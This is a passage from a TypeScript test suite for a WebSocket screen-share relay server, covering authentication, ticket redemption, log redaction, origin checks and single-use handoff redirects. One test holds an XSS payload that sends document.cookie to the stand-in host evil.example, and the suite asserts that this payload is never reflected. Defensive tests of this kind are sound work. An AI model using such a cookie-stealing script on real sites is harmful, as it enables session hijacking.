import { Writable, type Duplex } from "node:stream";
import { afterEach, describe, expect, it } from "vitest";
import type { FastifyInstance } from "fastify";
import { WebSocket } from "ws";
import { buildServer, sanitizeLoggedRequestUrl, type BuildServerOpts } from "../server.js";
import { buildInMemoryDeps } from "../services/deps.js";
import { issueAgentSession } from "../auth/agent.js";
import {
  HANDOFF_CAPABILITY_HEADER,
  validateCeremonyShareUrl,
} from "../routes/mcp-install.js";
import { validateUpstreamTicketUrl } from "../routes/human-takeover.js";
import {
  SETUP_CODE_HEADER,
  SHARE_SESSION_COOKIE_NAME,
} from "../routes/share-relay.js";

interface StartedServer {
  app: FastifyInstance;
  httpBase: string;
  wsBase: string;
  deps: ReturnType<typeof buildInMemoryDeps>;
}

const openServers: FastifyInstance[] = [];
const openSockets: WebSocket[] = [];

afterEach(async () => {
  for (const ws of openSockets.splice(0)) {
    try {
      ws.terminate();
    } catch {
      // Ignore cleanup errors.
    }
  }
  for (const app of openServers.splice(0)) {
    await app.close().catch(() => undefined);
  }
});

async function startTestServer(opts: BuildServerOpts = {}): Promise<StartedServer> {
  const deps = opts.deps ?? buildInMemoryDeps({ sessionSecret: "test-relay-secret-1234567890" });
  const app = await buildServer({
    ...opts,
    deps,
    installBaseUrl: opts.installBaseUrl ?? "https://trustysquire.ai/install",
    shareRelayPingIntervalMs: opts.shareRelayPingIntervalMs ?? 0,
  });
  const address = await app.listen({ port: 0, host: "127.0.0.1" });
  openServers.push(app);
  const wsBase = address.replace(/^http:/, "ws:");
  return { app, httpBase: address, wsBase, deps };
}

function trackWs(ws: WebSocket): WebSocket {
  openSockets.push(ws);
  return ws;
}

function waitForOpen(ws: WebSocket): Promise<void> {
  return new Promise((resolve, reject) => {
    ws.once("open", () => resolve());
    ws.once("error", reject);
  });
}

function waitForUnexpectedResponse(
  url: string,
  headers: Record<string, string> = {},
): Promise<{ statusCode: number; headers: Record<string, string | string[] | undefined> }> {
  return new Promise((resolve, reject) => {
    const ws = trackWs(new WebSocket(url, { headers }));
    ws.once("unexpected-response", (_req, res) => {
      res.resume();
      resolve({
        statusCode: res.statusCode ?? 0,
        headers: res.headers,
      });
    });
    ws.once("open", () => {
      ws.close();
      reject(new Error("Expected upgrade rejection, but WebSocket opened"));
    });
    ws.once("error", () => {
      // Ignore secondary error after unexpected-response.
    });
  });
}

function createMessageQueue(ws: WebSocket): {
  next: (timeoutMs?: number) => Promise<string>;
  nextJson: <T = Record<string, unknown>>(timeoutMs?: number) => Promise<T>;
} {
  const buffered: string[] = [];
  const waiters: Array<(val: string) => void> = [];
  ws.on("message", (data) => {
    const text = typeof data === "string" ? data : Buffer.from(data as Buffer).toString("utf8");
    const waiter = waiters.shift();
    if (waiter !== undefined) {
      waiter(text);
    } else {
      buffered.push(text);
    }
  });
  const next = (timeoutMs = 3_000): Promise<string> => {
    const existing = buffered.shift();
    if (existing !== undefined) return Promise.resolve(existing);
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        const idx = waiters.indexOf(onMsg);
        if (idx >= 0) waiters.splice(idx, 1);
        reject(new Error(`Timed out after ${timeoutMs}ms waiting for WS message`));
      }, timeoutMs);
      const onMsg = (val: string) => {
        clearTimeout(timer);
        resolve(val);
      };
      waiters.push(onMsg);
    });
  };
  return {
    next,
    nextJson: async <T = Record<string, unknown>>(timeoutMs = 3_000): Promise<T> =>
      JSON.parse(await next(timeoutMs)) as T,
  };
}

function extractShareCookiePair(setCookieHeader: string | null): string {
  expect(setCookieHeader).toBeTruthy();
  const pair = setCookieHeader!.split(";")[0]!.trim();
  expect(pair.startsWith(`${SHARE_SESSION_COOKIE_NAME}=`)).toBe(true);
  return pair;
}

async function initiateCeremony(httpBase: string): Promise<{
  setupCode: string;
  handoffCapability: string;
}> {
  const res = await fetch(`${httpBase}/v1/mcp/install/initiate`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ agent_identity: "claude-code" }),
  });
  expect(res.status).toBe(201);
  const body = (await res.json()) as {
    setup_code: string;
    handoff_capability: string;
  };
  return {
    setupCode: body.setup_code,
    handoffCapability: body.handoff_capability,
  };
}

async function createPairedAccountAndTokens(deps: ReturnType<typeof buildInMemoryDeps>): Promise<{
  accountId: string;
  agentToken: string;
  machineToken: string;
}> {
  const now = new Date();
  const account = await deps.accountStore.createAccount(
    `relay-user-${Math.random().toString(36).slice(2)}@example.com`,
    "Relay User",
  );
  const issuedAgent = issueAgentSession({
    account_id: account.id,
    agent_identity: "claude-code",
    agent_version: "1.4.1",
    now,
  });
  await deps.agentSessionStore.insert(issuedAgent.record);
  const machineRow = await deps.machineTokenStore.issue(now);
  await deps.machineTokenStore.markPaired(machineRow.token, account.id);
  return {
    accountId: account.id,
    agentToken: issuedAgent.raw_token,
    machineToken: machineRow.token,
  };
}

describe("ShareRelay (first-party live.trustysquire.ai WebSocket relay)", () => {
  it("authenticates ceremony broker with x-setup-code + x-handoff-capability and works end-to-end with /c/:shortCode", async () => {
    const { httpBase, wsBase } = await startTestServer({
      shareRelayPublicOrigin: "https://live.trustysquire.ai",
      shareRelayFlyMachineId: "e82d93a1f04c81",
    });
    const { setupCode, handoffCapability } = await initiateCeremony(httpBase);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: {
          [SETUP_CODE_HEADER]: setupCode,
          [HANDOFF_CAPABILITY_HEADER]: handoffCapability,
        },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);

    brokerWs.send(
      JSON.stringify({
        relay: "register",
        handoffBaseUrl: "https://trustysquire.ai",
      }),
    );
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();
    expect(ready.relay).toBe("ready");
    expect(ready.ticket).toMatch(/^e82d93a1f04c81\.[A-Za-z0-9_-]{32,}$/);
    expect(ready.url).toBe(`https://live.trustysquire.ai/s/${ready.ticket}/`);

    // Both takeover and ceremony URL validators accept Fly-prefixed first-party relay URLs.
    expect(validateUpstreamTicketUrl(ready.url, false)).toBe(ready.url);
    expect(validateCeremonyShareUrl(ready.url, { allowLoopbackHttp: false })).toBe(ready.url);

    // Register short ceremony URL `/c/:shortCode` pointing at `https://live.trustysquire.ai/s/<ticket>/`.
    const regRes = await fetch(`${httpBase}/v1/mcp/install/${encodeURIComponent(setupCode)}/share-url`, {
      method: "POST",
      headers: {
        "content-type": "application/json",
        [HANDOFF_CAPABILITY_HEADER]: handoffCapability,
      },
      body: JSON.stringify({ upstream_url: ready.url }),
    });
    expect(regRes.status).toBe(200);
    const regBody = (await regRes.json()) as { short_code: string; short_url: string };
    expect(regBody.short_url).toBe(`https://trustysquire.ai/c/${regBody.short_code}`);

    // GET /c/:shortCode redirects 303 to the live.trustysquire.ai ticket URL (never trycloudflare).
    const shortRes = await fetch(`${httpBase}/c/${regBody.short_code}`, { redirect: "manual" });
    expect(shortRes.status).toBe(303);
    expect(shortRes.headers.get("location")).toBe(ready.url);
  });

  it("authenticates runtime brokers via agent session bearer token OR paired machine token", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { agentToken, machineToken } = await createPairedAccountAndTokens(deps);

    // 1. Agent session Bearer token.
    const brokerA = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const qA = createMessageQueue(brokerA);
    await waitForOpen(brokerA);
    brokerA.send(JSON.stringify({ relay: "register" }));
    const readyA = await qA.nextJson<{ relay: string; ticket: string; url: string }>();
    expect(readyA.relay).toBe("ready");
    expect(readyA.url).toBe(`${httpBase}/s/${readyA.ticket}/`);

    // 2. Paired machine token via x-machine-token.
    const brokerB = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { "x-machine-token": machineToken },
      }),
    );
    const qB = createMessageQueue(brokerB);
    await waitForOpen(brokerB);
    brokerB.send(JSON.stringify({ relay: "register" }));
    const readyB = await qB.nextJson<{ relay: string; ticket: string; url: string }>();
    expect(readyB.relay).toBe("ready");
    expect(readyB.url).toBe(`${httpBase}/s/${readyB.ticket}/`);
  });

  it("serves only the shipped viewer template and never executes or reflects broker-supplied HTML markup", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);

    // Malicious broker attempts to inject arbitrary script/HTML during registration.
    brokerWs.send(
      JSON.stringify({
        relay: "register",
        html: "<script>window.__pwned=true;fetch('https://evil.example/?c='+document.cookie)</script><div>pwned</div>",
        handoffBaseUrl: "https://trustysquire.ai",
      }),
    );
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();
    expect(ready.relay).toBe("ready");

    const pageRes = await fetch(`${httpBase}/s/${ready.ticket}/`);
    expect(pageRes.status).toBe(200);
    const html = await pageRes.text();
    // Served body is the shipped Trusty Squire viewer, not broker-supplied markup.
    expect(html).toContain('data-handoff-base="https://trustysquire.ai"');
    expect(html).toContain('new URL("stream", location.href)');
    expect(html).toContain('new URL("handoff", location.href)');
    expect(html).not.toContain("window.__pwned");
    expect(html).not.toContain("evil.example");
    expect(html).not.toContain("<div>pwned</div>");
  });

  it("redacts share tickets from request logs across HEAD, GET, handoff, and percent-encoded paths", async () => {
    const logLines: string[] = [];
    const logStream = new Writable({
      write(chunk, _enc, cb) {
        logLines.push(Buffer.isBuffer(chunk) ? chunk.toString("utf8") : String(chunk));
        cb();
      },
    });
    const { httpBase, wsBase, deps } = await startTestServer({
      logStream,
      shareRelayFlyMachineId: "e82d93a1f04c81",
    });
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register", handoffBaseUrl: "https://trustysquire.ai" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string }>();
    const ticketSuffix = ready.ticket.split(".")[1]!;

    // Unit-check sanitizer directly too.
    expect(sanitizeLoggedRequestUrl(`/s/${ready.ticket}`)).toBe("/s/[redacted]");
    expect(sanitizeLoggedRequestUrl(`/s/${ready.ticket}/`)).toBe("/s/[redacted]/");
    expect(sanitizeLoggedRequestUrl(`/s/${ready.ticket}/handoff?foo=bar`)).toBe(
      "/s/[redacted]/handoff",
    );
    expect(sanitizeLoggedRequestUrl(`/%73/${ready.ticket}/`)).toBe("/s/[redacted]/");

    // HEAD previewer requests must NOT burn the ticket AND must NOT log the ticket.
    expect((await fetch(`${httpBase}/s/${ready.ticket}`, { method: "HEAD" })).status).toBe(405);
    expect((await fetch(`${httpBase}/s/${ready.ticket}/`, { method: "HEAD" })).status).toBe(405);

    // Percent-encoded slashless GET and real GET + handoff must never log the ticket.
    const slashless = await fetch(`${httpBase}/s/${ready.ticket}`, { redirect: "manual" });
    expect(slashless.status).toBe(302);
    const redeemed = await fetch(`${httpBase}/s/${ready.ticket}/`);
    expect(redeemed.status).toBe(200);
    const cookiePair = extractShareCookiePair(redeemed.headers.get("set-cookie"));
    await fetch(`${httpBase}/s/${ready.ticket}/handoff`, {
      headers: { cookie: cookiePair },
      redirect: "manual",
    });
    await fetch(`${httpBase}/%73/${ready.ticket}/`, { headers: { cookie: cookiePair } });

    const allLogs = logLines.join("");
    expect(allLogs).toContain("/s/[redacted]");
    expect(allLogs).not.toContain(ready.ticket);
    expect(allLogs).not.toContain(ticketSuffix);
  });

  it("rejects unauthenticated, invalid, expired, unpaired, and cross-account broker upgrades", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { setupCode, handoffCapability } = await initiateCeremony(httpBase);
    const acct1 = await createPairedAccountAndTokens(deps);
    const acct2 = await createPairedAccountAndTokens(deps);
    const unpairedMachine = await deps.machineTokenStore.issue(new Date());

    // Missing auth -> 401.
    expect((await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`)).statusCode).toBe(401);

    // Partial ceremony headers -> 401.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          [SETUP_CODE_HEADER]: setupCode,
        })
      ).statusCode,
    ).toBe(401);

    // Wrong ceremony capability -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          [SETUP_CODE_HEADER]: setupCode,
          [HANDOFF_CAPABILITY_HEADER]: "wrong-capability-value",
        })
      ).statusCode,
    ).toBe(403);

    // Unknown agent token -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          authorization: "Bearer mcp_session_invalid_token_123456",
        })
      ).statusCode,
    ).toBe(403);

    // Unpaired machine token -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          "x-machine-token": unpairedMachine.token,
        })
      ).statusCode,
    ).toBe(403);

    // Mismatched agent + machine accounts -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          authorization: `Bearer ${acct1.agentToken}`,
          "x-machine-token": acct2.machineToken,
        })
      ).statusCode,
    ).toBe(403);

    // Finished ceremony -> 410.
    const claimed = await deps.pairingTokenStore.claim(
      setupCode,
      acct1.accountId,
      "mcp_session_dummy",
      new Date(),
    );
    expect(claimed).toBe(true);
    await deps.pairingTokenStore.markFinished(setupCode, new Date());
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          [SETUP_CODE_HEADER]: setupCode,
          [HANDOFF_CAPABILITY_HEADER]: handoffCapability,
        })
      ).statusCode,
    ).toBe(410);
  });

  it("redirects slashless /s/:ticket before redemption, enforces HEAD 405, ticket->cookie swap, ticket_redeemed signal, 410 replay, and shipped viewer WS + handoff paths", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(
      JSON.stringify({
        relay: "register",
        handoffBaseUrl: "https://trustysquire.ai",
      }),
    );
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();

    // HEAD on both `/s/:ticket` and `/s/:ticket/` returns 405 without burning the ticket.
    const headNoSlash = await fetch(`${httpBase}/s/${ready.ticket}`, { method: "HEAD" });
    expect(headNoSlash.status).toBe(405);
    expect(headNoSlash.headers.get("cache-control")).toBe("no-store");
    const headSlash = await fetch(`${httpBase}/s/${ready.ticket}/`, { method: "HEAD" });
    expect(headSlash.status).toBe(405);
    expect(headSlash.headers.get("cache-control")).toBe("no-store");

    // Slashless GET `/s/:ticket` redirects 302 to `/s/:ticket/` BEFORE consuming the ticket or issuing a cookie.
    const slashlessGet = await fetch(`${httpBase}/s/${ready.ticket}`, { redirect: "manual" });
    expect(slashlessGet.status).toBe(302);
    expect(slashlessGet.headers.get("location")).toBe(`/s/${ready.ticket}/`);
    expect(slashlessGet.headers.get("set-cookie")).toBeNull();

    // Following Location to `/s/:ticket/` redeems the ticket, emits `ticket_redeemed` to broker, and sets exact ShareGateway cookie.
    const finalPageUrl = new URL(slashlessGet.headers.get("location")!, httpBase).toString();
    const firstGet = await fetch(finalPageUrl, {
      headers: { "x-forwarded-proto": "https" },
    });
    expect(firstGet.status).toBe(200);
    const html = await firstGet.text();
    expect(html).toContain('new URL("stream", location.href)');
    expect(firstGet.headers.get("cache-control")).toBe("no-store");
    expect(firstGet.headers.get("referrer-policy")).toBe("no-referrer");
    expect(firstGet.headers.get("x-content-type-options")).toBe("nosniff");
    expect(firstGet.headers.get("x-frame-options")).toBe("DENY");
    const setCookie = firstGet.headers.get("set-cookie");
    expect(setCookie).toMatch(
      new RegExp(`^${SHARE_SESSION_COOKIE_NAME}=[A-Za-z0-9_-]+; HttpOnly; SameSite=Strict; Secure$`),
    );
    const cookiePair = extractShareCookiePair(setCookie);

    // Broker receives `ticket_redeemed` immediately on GET before any viewer WS connects.
    const redeemedMsg = await brokerQ.nextJson<{ relay: string; ticket: string }>();
    expect(redeemedMsg).toEqual({ relay: "ticket_redeemed", ticket: ready.ticket });

    // Shipped viewer resolves relative `stream` and `handoff` under `/s/<ticket>/` (NOT `/s/stream`),
    // and RFC 6265 default path (`/s/<ticket>`) matches both.
    const resolvedStreamUrl = new URL("stream", finalPageUrl);
    resolvedStreamUrl.protocol = "ws:";
    const resolvedHandoffUrl = new URL("handoff", finalPageUrl);
    expect(resolvedStreamUrl.pathname).toBe(`/s/${ready.ticket}/stream`);
    expect(resolvedHandoffUrl.pathname).toBe(`/s/${ready.ticket}/handoff`);

    // Open WS at the shipped viewer's resolved stream URL using the browser-issued cookie.
    const viewerWs = trackWs(
      new WebSocket(resolvedStreamUrl.toString(), {
        headers: { origin: httpBase, cookie: cookiePair },
      }),
    );
    await waitForOpen(viewerWs);
    const opened = await brokerQ.nextJson<{ relay: string; connId: string; url: string }>();
    expect(opened.relay).toBe("viewer_open");
    expect(opened.url).toBe(`/s/${ready.ticket}/stream`);

    // Publish handoff and hit the shipped viewer's resolved handoff URL using the same cookie.
    const targetHandoff = "https://trustysquire.ai/install/channels?handoff=slashless_ok_1";
    brokerWs.send(JSON.stringify({ relay: "publish_handoff", url: targetHandoff }));
    await new Promise((r) => setTimeout(r, 30));
    const handoffRes = await fetch(resolvedHandoffUrl.toString(), {
      headers: { cookie: cookiePair },
      redirect: "manual",
    });
    expect(handoffRes.status).toBe(302);
    expect(handoffRes.headers.get("location")).toBe(targetHandoff);

    // Replaying without the cookie (both slashless and with slash) returns 410 Gone.
    expect((await fetch(`${httpBase}/s/${ready.ticket}`, { redirect: "manual" })).status).toBe(410);
    expect((await fetch(`${httpBase}/s/${ready.ticket}/`)).status).toBe(410);

    // Returning viewer with valid cookie reloads cleanly.
    const reloadWithCookie = await fetch(`${httpBase}/s/${ready.ticket}/`, {
      headers: { cookie: cookiePair },
    });
    expect(reloadWithCookie.status).toBe(200);
  });

  it("enforces Origin + cookie checks, relays bidirectional frames, handles same-cookie reconnect (4000) with updated ?w=&h=&dpr=, and cleans up on broker disconnect", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();

    const firstGet = await fetch(`${httpBase}/s/${ready.ticket}/`);
    const cookiePair = extractShareCookiePair(firstGet.headers.get("set-cookie"));
    expect((await brokerQ.nextJson<{ relay: string }>()).relay).toBe("ticket_redeemed");

    // Missing Origin -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/s/${ready.ticket}/stream`, {
          cookie: cookiePair,
        })
      ).statusCode,
    ).toBe(403);

    // Cross-origin -> 403.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/s/${ready.ticket}/stream`, {
          origin: "https://evil.example.com",
          cookie: cookiePair,
        })
      ).statusCode,
    ).toBe(403);

    // Missing cookie -> 401.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/s/${ready.ticket}/stream`, {
          origin: httpBase,
        })
      ).statusCode,
    ).toBe(401);

    // Valid viewer connects with query params (frameInput + initial viewport).
    const streamPathWithQuery = `/s/${ready.ticket}/stream?frameInput=1&w=390&h=844&dpr=3`;
    const viewer1 = trackWs(
      new WebSocket(`${wsBase}${streamPathWithQuery}`, {
        headers: { origin: httpBase, cookie: cookiePair },
      }),
    );
    const viewer1Q = createMessageQueue(viewer1);
    await waitForOpen(viewer1);

    const opened1 = await brokerQ.nextJson<{ relay: string; connId: string; url: string }>();
    expect(opened1.relay).toBe("viewer_open");
    expect(opened1.connId.length).toBeGreaterThan(0);
    expect(opened1.url).toBe(streamPathWithQuery);

    // Broker -> Viewer frame relay.
    const framePayload = JSON.stringify({ type: "frame", data: "base64jpeg", width: 390, height: 844 });
    brokerWs.send(JSON.stringify({ relay: "to_viewer", connId: opened1.connId, data: framePayload }));
    expect(await viewer1Q.next()).toBe(framePayload);

    // Viewer -> Broker input relay.
    const inputPayload = JSON.stringify({ type: "pointer", action: "down", x: 100, y: 200 });
    viewer1.send(inputPayload);
    const fromViewer = await brokerQ.nextJson<{ relay: string; connId: string; data: string }>();
    expect(fromViewer).toEqual({
      relay: "from_viewer",
      connId: opened1.connId,
      data: inputPayload,
    });

    // Same-cookie proxy/viewer reload + reconnect with updated ?w=&h=&dpr= query params
    // succeeds without 410, closes prior viewer with 4000, and forwards the new query string.
    const proxyReload = await fetch(`${httpBase}/s/${ready.ticket}/`, {
      headers: { cookie: cookiePair },
    });
    expect(proxyReload.status).toBe(200);

    const viewer1Closed = new Promise<{ code: number; reason: string }>((resolve) => {
      viewer1.once("close", (code, reason) => resolve({ code, reason: reason.toString("utf8") }));
    });
    const reconnectedStreamPath = `/s/${ready.ticket}/stream?frameInput=1&w=844&h=390&dpr=3`;
    const viewer2 = trackWs(
      new WebSocket(`${wsBase}${reconnectedStreamPath}`, {
        headers: { origin: httpBase, cookie: cookiePair },
      }),
    );
    const viewer2Q = createMessageQueue(viewer2);
    await waitForOpen(viewer2);

    expect(await viewer1Closed).toEqual({ code: 4000, reason: "replaced_by_reconnect" });
    const msgAfterReconnect1 = await brokerQ.nextJson<{ relay: string; connId: string; code?: number }>();
    const msgAfterReconnect2 = await brokerQ.nextJson<{ relay: string; connId: string; url: string }>();
    expect(msgAfterReconnect1.relay).toBe("viewer_close");
    expect(msgAfterReconnect1.connId).toBe(opened1.connId);
    expect(msgAfterReconnect1.code).toBe(4000);
    expect(msgAfterReconnect2.relay).toBe("viewer_open");
    expect(msgAfterReconnect2.connId).not.toBe(opened1.connId);
    expect(msgAfterReconnect2.url).toBe(reconnectedStreamPath);

    // New viewer receives frames cleanly.
    brokerWs.send(
      JSON.stringify({ relay: "to_viewer", connId: msgAfterReconnect2.connId, data: '{"type":"control","state":"human"}' }),
    );
    expect(await viewer2Q.next()).toBe('{"type":"control","state":"human"}');

    // Closing broker WS tears down session and closes active viewer WS cleanly.
    const viewer2Closed = new Promise<number>((resolve) => {
      viewer2.once("close", (code) => resolve(code));
    });
    brokerWs.close(1000, "done");
    expect(await viewer2Closed).toBe(1000);

    // Ticket is gone after broker disconnect.
    const afterClose = await fetch(`${httpBase}/s/${ready.ticket}/`, {
      headers: { cookie: cookiePair },
    });
    expect(afterClose.status).toBe(404);
  });

  it("requires published handoff target (404 before publish), enforces single-use 302, and refuses rearming after consumption", async () => {
    const { httpBase, wsBase, deps } = await startTestServer();
    const { agentToken } = await createPairedAccountAndTokens(deps);

    const brokerWs = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(
      JSON.stringify({
        relay: "register",
        handoffBaseUrl: "https://trustysquire.ai",
      }),
    );
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();

    // Swap ticket for session cookie.
    const firstGet = await fetch(`${httpBase}/s/${ready.ticket}/`);
    const cookiePair = extractShareCookiePair(firstGet.headers.get("set-cookie"));
    expect((await brokerQ.nextJson<{ relay: string }>()).relay).toBe("ticket_redeemed");

    // Unauthenticated /handoff returns 401.
    const unauthHandoff = await fetch(`${httpBase}/s/${ready.ticket}/handoff`, { redirect: "manual" });
    expect(unauthHandoff.status).toBe(401);

    // Authenticated /handoff BEFORE publication MUST return 404 (no bare /install/channels fallback).
    const beforePublish = await fetch(`${httpBase}/s/${ready.ticket}/handoff`, {
      headers: { cookie: cookiePair },
      redirect: "manual",
    });
    expect(beforePublish.status).toBe(404);

    // Publish valid handoff URL, then try overwriting with an evil origin (must be ignored).
    const validTarget = "https://trustysquire.ai/install/channels?handoff=tok_abc123";
    brokerWs.send(JSON.stringify({ relay: "publish_handoff", url: validTarget }));
    brokerWs.send(
      JSON.stringify({ relay: "publish_handoff", url: "https://evil.example/install/channels?handoff=bad" }),
    );
    await new Promise((r) => setTimeout(r, 30));

    // Authenticated GET /handoff redirects 302 once.
    const handoffRes = await fetch(`${httpBase}/s/${ready.ticket}/handoff`, {
      headers: { cookie: cookiePair },
      redirect: "manual",
    });
    expect(handoffRes.status).toBe(302);
    expect(handoffRes.headers.get("location")).toBe(validTarget);

    // Attempting to rearm handoff after consumption fails with error and keeps 410 terminal.
    brokerWs.send(
      JSON.stringify({
        relay: "publish_handoff",
        url: "https://trustysquire.ai/install/channels?handoff=rearmed_tok_456",
      }),
    );
    const rearmErr = await brokerQ.nextJson<{ relay: string; error: string }>();
    expect(rearmErr).toEqual({ relay: "error", error: "handoff_already_consumed" });

    const replayHandoff = await fetch(`${httpBase}/s/${ready.ticket}/handoff`, {
      headers: { cookie: cookiePair },
      redirect: "manual",
    });
    expect(replayHandoff.status).toBe(410);
  });

  it("emits fly-replay header on HTTP (slashless, slash, handoff) and WS upgrade when ticket belongs to another Fly machine", async () => {
    const machineA = await startTestServer({
      shareRelayFlyMachineId: "a1b2c3d4e5f607",
      shareRelayPublicOrigin: "https://live.trustysquire.ai",
    });
    const machineB = await startTestServer({
      shareRelayFlyMachineId: "f0e1d2c3b4a596",
      shareRelayPublicOrigin: "https://live.trustysquire.ai",
    });
    const { agentToken } = await createPairedAccountAndTokens(machineA.deps);

    const brokerWs = trackWs(
      new WebSocket(`${machineA.wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${agentToken}` },
      }),
    );
    const brokerQ = createMessageQueue(brokerWs);
    await waitForOpen(brokerWs);
    brokerWs.send(JSON.stringify({ relay: "register" }));
    const ready = await brokerQ.nextJson<{ relay: string; ticket: string; url: string }>();
    expect(ready.ticket.startsWith("a1b2c3d4e5f607.")).toBe(true);

    // Viewer hits Machine B for Machine A's ticket -> Machine B responds with fly-replay!
    const slashlessReplay = await fetch(`${machineB.httpBase}/s/${ready.ticket}`, { redirect: "manual" });
    expect(slashlessReplay.status).toBe(200);
    expect(slashlessReplay.headers.get("fly-replay")).toBe("instance=a1b2c3d4e5f607");

    const pageReplay = await fetch(`${machineB.httpBase}/s/${ready.ticket}/`);
    expect(pageReplay.status).toBe(200);
    expect(pageReplay.headers.get("fly-replay")).toBe("instance=a1b2c3d4e5f607");
    expect(await pageReplay.text()).toBe("");

    const handoffReplay = await fetch(`${machineB.httpBase}/s/${ready.ticket}/handoff`);
    expect(handoffReplay.status).toBe(200);
    expect(handoffReplay.headers.get("fly-replay")).toBe("instance=a1b2c3d4e5f607");
    expect(await handoffReplay.text()).toBe("");

    const wsReplay = await waitForUnexpectedResponse(`${machineB.wsBase}/s/${ready.ticket}/stream`, {
      origin: "https://live.trustysquire.ai",
    });
    expect(wsReplay.statusCode).toBe(200);
    expect(wsReplay.headers["fly-replay"]).toBe("instance=a1b2c3d4e5f607");

    // Ticket with Machine B's own prefix that doesn't exist locally returns 404 (no replay loop).
    const ownMissing = await fetch(
      `${machineB.httpBase}/s/f0e1d2c3b4a596.nonexistentticket1234567890/`,
    );
    expect(ownMissing.status).toBe(404);
    expect(ownMissing.headers.get("fly-replay")).toBeNull();
  });

  it("reserves session capacity at upgrade (bounding pending unregistered sockets), releases on exit, and enforces trusted handoffBaseUrl", async () => {
    const { wsBase, deps } = await startTestServer({
      shareRelayMaxConcurrentSessions: 2,
      shareRelayMaxSessionsPerPrincipal: 1,
    });
    const acct1 = await createPairedAccountAndTokens(deps);
    const acct2 = await createPairedAccountAndTokens(deps);
    const acct3 = await createPairedAccountAndTokens(deps);

    // Untrusted handoffBaseUrl is rejected and releases its reservation on close.
    const badBaseBroker = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acct1.agentToken}` },
      }),
    );
    const badBaseQ = createMessageQueue(badBaseBroker);
    const badBaseClosed = new Promise<void>((resolve) => badBaseBroker.once("close", () => resolve()));
    await waitForOpen(badBaseBroker);
    badBaseBroker.send(
      JSON.stringify({
        relay: "register",
        handoffBaseUrl: "https://evil.example.com",
      }),
    );
    const badBaseErr = await badBaseQ.nextJson<{ relay: string; error: string }>();
    expect(badBaseErr).toEqual({ relay: "error", error: "invalid_handoff_base_url" });
    await badBaseClosed;

    // Pending UNREGISTERED broker socket for acct1 immediately reserves per-principal capacity.
    const pending1 = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acct1.agentToken}` },
      }),
    );
    await waitForOpen(pending1);

    // Second socket for acct1 is immediately rejected (429) even though pending1 never sent register.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          authorization: `Bearer ${acct1.agentToken}`,
        })
      ).statusCode,
    ).toBe(429);

    // Pending UNREGISTERED broker socket for acct2 fills global cap (2).
    const pending2 = trackWs(
      new WebSocket(`${wsBase}/v1/share/relay`, {
        headers: { authorization: `Bearer ${acct2.agentToken}` },
      }),
    );
    await waitForOpen(pending2);

    // Third socket (acct3) immediately hits global cap (503) even while pending1/pending2 are unregistered.
    expect(
      (
        await waitForUnexpectedResponse(`${wsBase}/v1/share/relay`, {
          authorization: `Bearer ${acct3.agentToken}`,
        })
      ).statusCode,
    ).toBe(503);

    // Closing pending1 releases both its global and per-principal reservation.
